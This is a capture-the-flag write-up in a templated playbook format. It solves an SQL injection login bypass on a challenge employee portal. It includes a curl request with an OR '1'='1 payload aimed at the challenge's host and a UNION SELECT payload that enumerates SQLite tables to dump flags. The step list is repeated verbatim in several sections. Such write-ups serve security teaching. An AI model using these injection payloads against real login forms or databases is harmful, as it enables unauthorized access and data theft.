# SQ-WHELL — SQLi Login Bypass

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7C7AB2900DE98C99`
> Repository: Nate-br/ethiopian-ctf-writeups
> Original path: ADWA CTF/web/SQ-WHELL — SQLi Login Bypass.md
> Source: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/ADWA%20CTF/web/SQ-WHELL%20—%20SQLi%20Login%20Bypass.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** ADWA CTF
**Difficulty:** 

## Description

An employee portal with a login form. The server helpfully returns the raw SQL query in the response, making exploitation straightforward — no blind techniques needed.

## Concept

An employee portal with a login form. The server helpfully returns the raw SQL query in the response, making exploitation straightforward — no blind techniques needed.

## Objective

Reproduce the documented solution for SQ-WHELL — SQLi Login Bypass and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Reconnaissance
- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl

## Phases

### recon: Reconnaissance

Login sends a JSON POST to /api/lab/login: The server returns the raw SQL query in the response:

Documented artifact:
{
  "success": false,
  "query": "SELECT id, username, role, email FROM users WHERE username = 'admin' AND password = <REDACTED_SECRET>'",
  "message": "Invalid credentials"
}

**Expected:** {"username": "admin", "password": "admin"}

### exploitation: Solution

1. Bypass the login. Standard OR 1=1 injection in the username field: Response confirms success: 2. Enumerate the internal endpoints. Authenticated with the token, three SQLi-exploitable endpoints become available: 3. Enumerate the database. Using the craft endpoint (simplest — no LIKE wrapper) with UNION injection: Found 4 tables: users, products, tasks, flags. 4. Check the flags table schema: 5. Dump both flags: Result: Confirmed on the products endpoint, which returns a flag field in its JSON

```bash
curl -s "https://nexacorp-4qlx.onrender.com/api/lab/login" \
  -H "Content-Type: application/json" \
  -d '{"username":"admin' OR '1'='1","password":"x"}'
```

**Expected:** products : [REDACTED]
search   : [REDACTED]

### exploitation: Solution (command 2)

1. Bypass the login. Standard OR 1=1 injection in the username field: Response confirms success: 2. Enumerate the internal endpoints. Authenticated with the token, three SQLi-exploitable endpoints become available: 3. Enumerate the database. Using the craft endpoint (simplest — no LIKE wrapper) with UNION injection: Found 4 tables: users, products, tasks, flags. 4. Check the flags table schema: 5. Dump both flags: Result: Confirmed on the products endpoint, which returns a flag field in its JSON

Documented artifact:
{
  "success": true,
  "query": "SELECT id, username, role, email FROM users WHERE username = 'admin' OR '1'='1' AND password = 'x'",
  "token": "eyJhbG...",
  "user": {"id":1, "username":"admin", "role":"admin", "email":"admin@corp.internal"}
}

**Expected:** products : [REDACTED]
search   : [REDACTED]

### exploitation: Solution (command 3)

1. Bypass the login. Standard OR 1=1 injection in the username field: Response confirms success: 2. Enumerate the internal endpoints. Authenticated with the token, three SQLi-exploitable endpoints become available: 3. Enumerate the database. Using the craft endpoint (simplest — no LIKE wrapper) with UNION injection: Found 4 tables: users, products, tasks, flags. 4. Check the flags table schema: 5. Dump both flags: Result: Confirmed on the products endpoint, which returns a flag field in its JSON

Documented artifact:
' UNION SELECT 1,tbl_name,3 FROM sqlite_master --

**Expected:** products : [REDACTED]
search   : [REDACTED]

## Lessons Learned

- Reflective error messages that include the raw SQL query make SQLi trivially exploitable — no blind techniques needed.
- UNION-based SQLi works when the column count is matched; sqlite_master reveals all tables.
- Multiple endpoints, same vulnerability — the app had three independent SQLi points, all feeding into the same flags table.

## Source

- Repository: `Nate-br/ethiopian-ctf-writeups`
- Path: `ADWA CTF/web/SQ-WHELL — SQLi Login Bypass.md`
- Commit: `d4d7fb1eb4726f6088db6b8db57db8802e6d1712`
- URL: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/ADWA%20CTF/web/SQ-WHELL%20—%20SQLi%20Login%20Bypass.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
